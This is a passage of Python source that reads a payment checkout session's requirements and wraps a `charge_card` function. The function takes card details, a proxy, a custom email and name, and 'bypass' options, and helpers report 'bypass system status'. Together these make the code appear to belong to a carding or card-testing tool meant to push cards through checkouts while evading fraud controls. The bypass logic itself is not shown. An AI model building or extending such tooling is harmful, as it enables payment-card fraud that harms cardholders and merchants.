        billing_collection = checkout_options.get("billing_address_collection", "auto")
        result["billing_mode"] = billing_collection
        result["requires_full_address"] = (billing_collection == "required")
        result["requires_postal_only"] = (billing_collection == "auto")
        
        phone_coll = checkout_options.get("phone_number_collection", {})
        result["requires_phone"] = phone_coll.get("enabled", False)
        
        shipping_coll = checkout_options.get("shipping_address_collection", {})
        result["requires_shipping"] = bool(shipping_coll and shipping_coll.get("allowed_countries"))
        
        consent = checkout_options.get("consent_collection", {}) or init_data.get("consent_collection", {}) or {}
        result["requires_tos"] = (consent.get("terms_of_service", "") == "required")
        
    except Exception as e:
        result["error"] = f"Connection error: {str(e)[:50]}"
    
    return result


async def charge_card(
    card: Dict[str, str],
    checkout_data: Dict[str, Any],
    proxy: str = None,
    custom_email: str = None,
    custom_name: str = None,
    use_bypass: bool = None,
    bypass_strength: str = None
) -> Dict[str, Any]:
    """Async wrapper for charge_card_sync with bypass options"""
    return await asyncio.to_thread(
        charge_card_sync, card, checkout_data,
        proxy, custom_email, custom_name, 2,
        use_bypass, bypass_strength
    )


def get_last_debug() -> Dict:
    """Return the last confirm debug info"""
    return _last_confirm_debug


def get_bypass_status() -> Dict:
    """Get current bypass system status"""
    return get_bypass_config()